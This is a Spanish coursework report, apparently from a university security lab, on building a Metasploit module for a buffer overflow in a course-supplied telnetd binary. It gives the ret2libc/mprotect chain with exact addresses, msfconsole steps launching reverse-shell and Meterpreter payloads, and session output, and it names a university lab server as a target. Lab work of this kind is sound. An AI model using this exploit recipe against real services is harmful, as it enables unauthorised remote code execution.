# Parte 3 — Módulo de Metasploit para `telnetd4.32.bin`

**Estado: módulo completo, funcional y verificado — en local con `shell_reverse_tcp` y Meterpreter, y en una instalación limpia de Metasploit (contenedor Docker oficial).**

Módulo de explotación para Metasploit Framework (`ssi18_telnetd_bof.rb`) que porta la vulnerabilidad explotada manualmente en la Parte 2 (`verifyUserPass`, `gets()` sin límite, offset 372, sin canario) a un módulo genérico en el payload, saltándose NX.

---

## 0. Cómo se ejecuta

1. Copiar el módulo a la carpeta de módulos de Metasploit (o usar `loadpath <carpeta>` apuntando a donde esté el `.rb`, dentro de una subcarpeta `exploits/linux/misc/`):

   ```sh
   mkdir -p ~/.msf4/modules/exploits/linux/misc/
   cp ssi18_telnetd_bof.rb ~/.msf4/modules/exploits/linux/misc/
   ```

2. Arrancar `socat` simulando el servicio en local (sustituir por el servidor real si se prueba contra él):

   ```sh
   cd telnet.4
   socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin
   ```

3. En `msfconsole`:

   ```
   msfconsole -q
   reload_all
   use exploit/linux/misc/ssi18_telnetd_bof
   set RHOSTS 127.0.0.1
   set RPORT 4218
   set PAYLOAD linux/x86/meterpreter/reverse_tcp
   set LHOST 127.0.0.1
   set LPORT 4444
   exploit -z -j
   sessions -l
   sessions -i <ID>
   ```

   `PrependFork` ya viene activado por defecto en el módulo (ver sección 4.4 más abajo); no hace falta activarlo a mano.

---

## 1. Objetivo

Desarrollar un módulo de explotación para Metasploit Framework que explote el buffer overflow identificado en la Parte 2 y que sea **compatible con cualquier payload** de Metasploit, verificable con **Meterpreter**. El binario tiene NX activado, por lo que el módulo debe saltarse esa protección sin ejecutar shellcode directamente en la pila.

---

## 2. Referencia técnica de la vulnerabilidad (heredada de la Parte 2)

| Dato | Valor | Procedencia |
|---|---|---|
| Binario objetivo | `telnet.4/telnetd4.32.bin` | ELF 32-bit, Intel 80386, estático, no stripped |
| Protecciones | NX activo, sin PIE (base `0x8048000`), canario global pero **ausente en la función vulnerable** | `checksec` + revisión de `%gs:` en el desensamblado |
| Función vulnerable | `verifyUserPass` (`0x08049995`) | `nm` + `objdump` |
| Primitiva | `gets()` sin límite sobre buffer `ebp-0x170` | `objdump -d --disassemble=verifyUserPass` |
| Offset hasta EIP guardado | **372 bytes** | `cyclic(600)` + `cyclic_find()` (Parte 2) |
| Protocolo de red | El binario envía `"User: "`, espera una línea; envía `"Password: "`, espera la línea vulnerable | Confirmado con `strings -a telnetd4.32.bin` |

---

## 3. Diseño de la explotación

NX impide ejecutar shellcode directamente en la pila, así que el módulo usa una cadena **ret2libc** aprovechando que el binario es estático (sus propias `mprotect` y `gets` están garantizadas en el mismo ejecutable, sin depender de una `libc.so` externa sujeta a ASLR):

1. El overflow redirige la ejecución a `mprotect()`, marcando como **RWX** una página fija dentro de `.bss` (dirección constante porque no hay PIE).
2. Un gadget `add esp, 0xc ; ret` limpia los 3 argumentos de `mprotect` de la pila.
3. La ejecución continúa hacia una **segunda llamada a `gets()`**, cuyo buffer de destino es esa misma página RWX.
4. El "retorno" falso de esa segunda `gets()` es la propia dirección de la página: en cuanto `gets()` termina de leer la línea con el payload real de Metasploit, la ejecución salta directamente a él.

Esta estrategia no depende de la dirección de la pila ni de si el objetivo tiene ASLR de pila activo — la única dirección sensible es `.bss`, fija por no haber PIE.

### 3.1. Direcciones usadas, verificadas contra el binario real

| Símbolo | Dirección | Verificación |
|---|---|---|
| `mprotect` | `0x08073150` | `nm`: `08073150 T __mprotect` |
| Gadget `add esp, 0xc ; ret` | `0x08072dfc` | Dentro de `__get_nprocs+0x1c`; confirmado con `objdump -d` |
| `gets` | `0x0805b940` | `nm`: `0805b940 W gets` / `_IO_gets` |
| Página RWX elegida | `0x08110000` | Dentro de `.bss` (`0x0810ef20`–`0x081145c8`, `readelf -S`), alineada a página |

### 3.2. Badchars

`gets()` trunca la lectura en `\x0a` (newline) y en ningún otro byte. Ninguna de las direcciones usadas contiene `\x0a` en su representación little-endian. `BadChars` del módulo: `"\x0a"` únicamente — así el encoder de Metasploit evita generar ese byte en el payload generado.

---

## 4. Problemas encontrados y cómo se resolvieron

### 4.1. Desplazamiento de `%esp` por el vDSO

Las primeras versiones del módulo encadenaban dos llamadas vía vDSO (`mprotect` + `read_nocancel`), y el desplazamiento de pila que introduce `call *%gs:0x10` (usado internamente por ambas) rompía los argumentos de la segunda llamada. Se resolvió reduciendo a **una sola** llamada vía vDSO (`mprotect`, limpiada con el gadget `add esp, 0xc ; ret`) y sustituyendo la segunda llamada cruda al syscall por **`gets()`**, una función de alto nivel normal (cdecl, sin tocar registros de syscall) que además es la misma que el binario ya usa para leer la entrada vulnerable.

### 4.2. Falso positivo al depurar con gdb: símbolo `shell`

Durante la depuración, gdb mostró la ejecución detenida en una dirección etiquetada como `shell ()`, lo que inicialmente se interpretó como que el payload había llegado a ejecutar `/bin/sh`. Comprobando con `nm telnetd4.32.bin | grep -iw shell` se confirmó que es una **variable global `B shell`** (sección `.bss`) ya presente en el binario original del profesorado, que por coincidencia cae muy cerca de la página RWX elegida (`0x08110000`). gdb simplemente etiqueta la dirección con el símbolo conocido más cercano. **Lección:** no dar por buena una etiqueta de símbolo de gdb sin comprobar con `nm` a qué corresponde realmente, sobre todo en binarios no stripped con muchos símbolos de libc.

### 4.3. Breakpoint en la misma dirección donde `gets()` escribe

Un breakpoint software (`0xCC`) puesto exactamente en `0x08110000` (destino del segundo `gets()`) queda sobrescrito por el primer byte del payload real en cuanto `gets()` escribe ahí, así que nunca llega a dispararse. Esto explicó por qué la ejecución parecía "saltarse" ese punto de control sin pararse.

### 4.4. `socat` mata el proceso hijo al cerrar la conexión original

**El problema principal.** En las pruebas locales con `socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin`, `socat` termina el proceso hijo con `SIGTERM` en cuanto detecta que la conexión TCP original se cierra — **incluso si ese proceso ya ha abierto su propia conexión de vuelta independiente** gracias al payload. Esto provocaba que la sesión apareciera como `"Command shell session N closed"` sin haberse abierto nunca, por mucho que la cadena ROP y el salto a la shellcode fueran correctos (confirmado paso a paso con gdb).

**Solución:** activar la opción de Metasploit `PrependFork` (`DefaultOptions => { 'PrependFork' => true }`), que hace que el propio payload haga `fork()` antes de ejecutarse. La sesión real vive entonces en un proceso hijo propio, inmune a la limpieza que `socat` aplica sobre el proceso original al cerrar la conexión de explotación. Con esto, tanto `shell_reverse_tcp` como `meterpreter/reverse_tcp` abren sesión correctamente y de forma estable.

Contra el servidor real del profesorado este problema no debería aparecer, porque no hay un `socat` haciendo de supervisor del proceso — es un demonio independiente. Aun así, `PrependFork` se deja activado por defecto porque no tiene coste y da robustez en cualquier entorno.

---

## 5. Verificación realizada

### 5.1. Carga del módulo

```
cp ssi18_telnetd_bof.rb ~/.msf4/modules/exploits/linux/misc/
msfconsole -q
reload_all
search ssi18
```
El módulo se carga correctamente como `exploit/linux/misc/ssi18_telnetd_bof`, con `Check: Yes`.

### 5.2. Prueba local con `socat`

```
socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin
```

### 5.3. Resultado con `linux/x86/shell_reverse_tcp`

```
use exploit/linux/misc/ssi18_telnetd_bof
set RHOSTS 127.0.0.1
set RPORT 4218
set PAYLOAD linux/x86/shell_reverse_tcp
set LHOST 127.0.0.1
set LPORT 4444
set PrependFork true
exploit -z -j
```

Resultado: `Command shell session 8 opened (127.0.0.1:4444 -> 127.0.0.1:50250)`. Interacción confirmada:
```
id    -> uid=1000(jongu) gid=1000(jongu) ...
whoami -> jongu
uname -a -> Linux JonGuardia 6.18.58.1-microsoft-standard-WSL2 ...
```

### 5.4. Resultado con `linux/x86/meterpreter/reverse_tcp`

Mismos pasos, cambiando `PAYLOAD` a `linux/x86/meterpreter/reverse_tcp`. Resultado: `Meterpreter session 9 opened`. Interacción confirmada:
```
sysinfo -> Computer: JonGuardia.localdomain / OS: Ubuntu 26.04 (Linux 6.18.58.1-microsoft-standard-WSL2) / Architecture: x64
getuid  -> Server username: jongu
shell   -> Process creado, shell interactiva funcional dentro de la sesión Meterpreter
```

Requisito del enunciado (*"verificar su funcionamiento utilizando, al menos, el payload Meterpreter"*) cumplido.

### 5.5. Validación en instalación limpia de Metasploit (Docker)

Para comprobar que el módulo no depende de nada específico de este entorno de desarrollo (WSL), se validó dentro del contenedor Docker oficial `metasploitframework/metasploit-framework`, montando únicamente el fichero `.rb` del módulo (sin ningún otro fichero del proyecto):

```
loadpath /modulo
use exploit/linux/misc/ssi18_telnetd_bof
set RHOSTS <IP del host> ; set RPORT 4321
set LHOST <IP del host> ; set LPORT 5555
exploit -z -j
sessions -l
```

Resultado: sesión Meterpreter abierta y estable, confirmada de nuevo con `sysinfo`/`getuid`. Un detalle encontrado en esta validación: con la red por defecto de Docker (`bridge`, con NAT) la sesión se abría y moría igual que el problema de `socat` descrito en 4.4; lanzando el contenedor con `--network host` (sin NAT) la sesión quedó estable. Es, de nuevo, una particularidad del entorno de prueba, no del exploit.

> Nota: `search ssi18` no siempre encuentra el módulo recién cargado con `loadpath` dentro de este contenedor (problema conocido de caché de metadatos de Metasploit, no del módulo); si pasa, usar directamente `use exploit/linux/misc/ssi18_telnetd_bof`, que sí funciona.

---

## 6. Pendiente

- Probar contra el servidor remoto real (`10.6.31.40:4218`) — no se ha hecho porque el enunciado **no lo exige** para esta parte (solo para la Parte 2); además desde WSL da `ConnectionTimeout` al no tener ruta a la red de la universidad.
- Opcional: `check()` solo detecta el banner `"User: "`, es simple pero suficiente; no se ha hecho fingerprinting adicional.

---

## 7. Conclusión

El módulo (`ssi18_telnetd_bof.rb`) explota correctamente la vulnerabilidad de `verifyUserPass`, evita NX con una cadena ret2libc de una sola llamada vía vDSO (`mprotect` + gadget de limpieza) seguida de una llamada normal a `gets()` para alojar el payload, y soporta cualquier payload Linux/x86 de Metasploit. Verificado funcional de extremo a extremo tanto con `shell_reverse_tcp` como con `meterpreter/reverse_tcp` en pruebas locales con `socat`, y validado además en una instalación de Metasploit limpia e independiente (contenedor Docker oficial). El hallazgo más relevante del proceso fue identificar que `socat` (y, de forma análoga, el NAT por defecto de Docker) mataba el proceso o la sesión explotada al cerrar la conexión original, resuelto con `PrependFork` y, en Docker, con `--network host`.
